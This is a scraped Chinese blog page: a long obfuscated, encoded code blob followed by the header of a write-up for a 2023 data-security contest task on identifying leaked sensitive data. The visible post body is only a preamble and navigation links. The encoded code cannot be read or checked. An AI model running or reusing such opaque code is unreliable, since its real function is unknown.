KZtCFOzYaWyLJEfnJ5ypltcPvNtVPNXVPNtVTAioaEyoaDfqUyjMFN9VUOupaAyK2AioaEyoaDboTyhMKZcPtbtVPNtnJLtqUyjMFN9CFNaqTSvoTHaBtbtVPNtVPNtVTEuqTSoMzyfMJ5uoJIqJlqgMKEuW11oW2uyLJEypvqqVQ0tL29hqTIhqSfanTIuMTIlW10hL29jrFtcPvNtVPNtVPNtMTS0LIgznJkyozSgMI1oW21yqTRaKIfaoTIhM3EbW10tCFOfMJ4bL29hqTIhqSfaMTS0LFqqXDbtVPNtVPNtVTEuqTSoMzyfMJ5uoJIqJlqxLKEuW10tCFOwo250MJ50JlqxLKEuW10hL29jrFtcPtbtVPNtVPNtVTMipvOcozEyrPjtnKEyoFOcovOyoaIgMKWuqTHbMTS0LIgznJkyozSgMI1oW21yqTRaKIfanTIuMTIlW10cBtbtVPNtVPNtVPNtVPOsMPN9VUg9PvNtVPNtVPNtVPNtVTyzVTy0MJ0hoT93MKVbXFOcovO2LKWcLaZ6PvNtVPNtVPNtVPNtVPNtVPOzo3VtnFOcovOlLJ5aMFuxLKEuJ2McoTIhLJ1yKIfaoJI0LFqqJlqfMJ5aqTtaKFx6PvNtVPNtVPNtVPNtVPNtVPNtVPNtK2EoMz9loJS0K3MupvuxLKEuJ2McoTIhLJ1yKIfaMTS0LFqqJ2yqJ2yhMTI4KFjtnKEyoF5fo3qypvtcXI0tCFOcPvNtVPNtVPNtVPNtVTEuqTSoMzyfMJ5uoJIqJ2LapS97nKEyoF5fo3qypvtcsFqqVQ0tK2DhL29jrFtcPvNtVPOyoTyzVUE5pTHtCG0tW2cmo24aBtbtVPNtVPNtVTEuqTSoMzyfMJ5uoJIqJlqgMKEuW11oW2uyLJEypvqqVQ0toTymqPuwo250MJ50JmOqYzgyrKZbXFxXVPNtVPNtVPOxLKEuJ2McoTIhLJ1yKIfaoJI0LFqqJlqfMJ5aqTtaKFN9VTkyovuwo250MJ50XDbtVPNtVPNtVNbtVPNtVPNtVTkcozImVQ0tJ10XVPNtVPNtVPOzo3VtoTyhMFOcovOwo250MJ50BtbtVPNtVPNtVPNtVPOsoPN9VSgqPvNtVPNtVPNtVPNtVTMipvOcqTIgVTyhVTEuqTSoMzyfMJ5uoJIqJlqgMKEuW11oW2uyLJEypvqqBtbtVPNtVPNtVPNtVPNtVPNtK2jhLKOjMJ5xXTkcozIonKEyoI0cPvNtVPNtVPNtVPNtVTkcozImYzSjpTIhMPusoPxXVPNtVPNtVPOxLKEuJ2McoTIhLJ1yKIfaMTS0LFqqVQ0toTyhMKZhL29jrFtcPtbtVPNtVPNtVTMipvOcozEyrPjtnKEyoFOcovOyoaIgMKWuqTHbMTS0LIgznJkyozSgMI1oW21yqTRaKIfanTIuMTIlW10cBtbtVPNtVPNtVPNtVPOsMPN9VUg9PvNtVPNtVPNtVPNtVTyzVTy0MJ0hoT93MKVbXFOcovO2LKWcLaZ6PvNtVPNtVPNtVPNtVPNtVPOzo3VtnFOcovOlLJ5aMFuxLKEuJ2McoTIhLJ1yKIfaoJI0LFqqJlqfMJ5aqTtaKFx6PvNtVPNtVPNtVPNtVPNtVPNtVPNtK2EoMz9loJS0K3MupvuxLKEuJ2McoTIhLJ1yKIfaMTS0LFqqJ2yqJ2yhMTI4KFjtnKEyoF5fo3qypvtcXI0tCFOcPvNtVPNtVPNtVPNtVTEuqTSoMzyfMJ5uoJIqJ2LapS97nKEyoF5fo3qypvtcsFqqVQ0tK2DhL29jrFtcPvNtVPOyoTyzVUE5pTHtCG0tW2kcozHaBtbtVPNtVPNtVTuyLJEypvN9VSfapTuiozHaYPNaL2IlqS9holpfVPqmL2uio2jaYPNaMJ1unJjaYPNaLzShn19wLKWxW10XVPNtVPNtVPOsMTS0LFN9VSgqPvNtVPNtVPNtVlOwo250MJ50VQ0tpzHhMzyhMTSfoPtaXPjbJ1k1ATHjZP1pqGyzLGIqXm8cYPy8XPjbJ15pqGEyZQNgKUH5MzR1KFgpMPxfClxaYPOwo250MJ50XDbtVPNtVPNtVTAioaEyoaDtCFOwo250MJ50YaAjoTy0XPpfWlxXVPNtVPNtVPOzo3VtnKEyoFOcovOwo250MJ50BtbtVPNtVPNtVPNtVPOsMPN9VSfarTIhoaxaKFb1PvNtVPNtVPNtVPNtVNbtVPNtVPNtVPNtVPO2YUE5pTHtCFOjLKWmMI9cqTIgXTy0MJ0cPvNtVPNtVPNtVPNtVNbtVPNtVPNtVPNtVPOcMvO2VTymVT5iqPOBo25yBtbtVPNtVPNtVPNtVPNtVPNtK2EonTIuMTIlYzyhMTI4XUE5pTHcKFN9VULXVPNtVPNtVPNtVPNtVPNtVS9xLKEuYzSjpTIhMPusMPxXVPNtVPNtVPNXVPNtVPNtVPOxLKEuJ2McoTIhLJ1yKIfaoJI0LFqqJlqbMJSxMKVaKFN9VTuyLJEypv5wo3O5XPxXVPNtVPNtVPOxLKEuJ2McoTIhLJ1yKIfaoJI0LFqqJlqfMJ5aqTtaKFN9VTkyovusMTS0LFxXVPNtVPNtVPOxLKEuJ2McoTIhLJ1yKIfaMTS0LFqqVQ0tK2EuqTRhL29jrFtcPtbtVPNtVPNtVTMipvOcozEyrPjtnKEyoFOcovOyoaIgMKWuqTHbMTS0LIgznJkyozSgMI1oW21yqTRaKIfanTIuMTIlW10cBtbtVPNtVPNtVPNtVPOsMPN9VUg9PvNtVPNtVPNtVPNtVTMipvOcVTyhVUWuozqyXTEuqTSoMzyfMJ5uoJIqJlqgMKEuW11oW2kyozq0nPqqXGbXVPNtVPNtVPNtVPNtVPNtVTyzVTEuqTSoMzyfMJ5uoJIqJlqxLKEuW11onI1onJ5xMKuqVPR9VPq4MJ5hrFp6PvNtVPNtVPNtVPNtVPNtVPNtVPNtK2EoMz9loJS0K3MupvuxLKEuJ2McoTIhLJ1yKIfaMTS0LFqqJ2yqJ2yhMTI4KFjtnKEyoF5fo3qypvtcXI0tCFOcPvNtVPNtVPNtVPNtVTEuqTSoMzyfMJ5uoJIqJ2LapS97nKEyoF5fo3qypvtcsFqqVQ0tK2DhL29jrFtcPtcxMJLtoTIun3qipzgsMz9lK3E4qPujLKEbYPOznJkyozSgMFx6PvNtVPOaoT9vLJjtpzImqJk0PvNtVPO3nKEbVT9jMJ4bpTS0nPjtMJ5wo2Ecozp9W3I0Mv04WlxtLKZtMwbXVPNtVPNtVPOfnJ5yplN9VTLhpzIuMTkcozImXPxXVPNtVNbtVPNtL29hqTIhqPk0rKOyVQ0tpTSlp2IsL29hqTIhqPufnJ5yplxXPvNtVPOcMvO0rKOyVQ09VPq0LJWfMFp6PvNtVPNtVPNtMz9lVTy0MJ0tnJ4tL29hqTIhqSfanTIuMTIlW106PvNtVPNtVPNtVPNtVTyzVTy0MJ0hoT93MKVbXFOcovO2LKWcLaZ6PvNtVPNtVPNtVPNtVPNtVPOzo3VtqvOcovOwo250MJ50JlqxLKEuW106PvNtVPNtVPNtVPNtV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
```

THE END

xml version="1.0" standalone="no"?

0

分享

二维码

xml version="1.0" standalone="no"?
 海报

2023 数字中国创新大赛网络数据安全产业人才挑战赛 数据安全 数据分析 敏感数据泄露识别 Writeup

前记
博客太久没写了，一直想更新 Yubikey 的教程，但是每次新建 Markdown 都没动力继续写，想来想去还是该写写了，再不写就真的要长蜘蛛网了，所以把前几天的……

![](./images/04.webp)

[Windows 固定文件夹到快速访问“执行读取操作时发生磁盘错误”](https://www.wd-ljt.com/post/0206/978.html)

[<<上一篇](https://www.wd-ljt.com/post/0206/978.html)

[使用 GPG 连接 SSH](https://www.wd-ljt.com/post/0614/1000.html)

[下一篇>>](https://www.wd-ljt.com/post/0614/1000.html)

文章目录

关闭

目 录
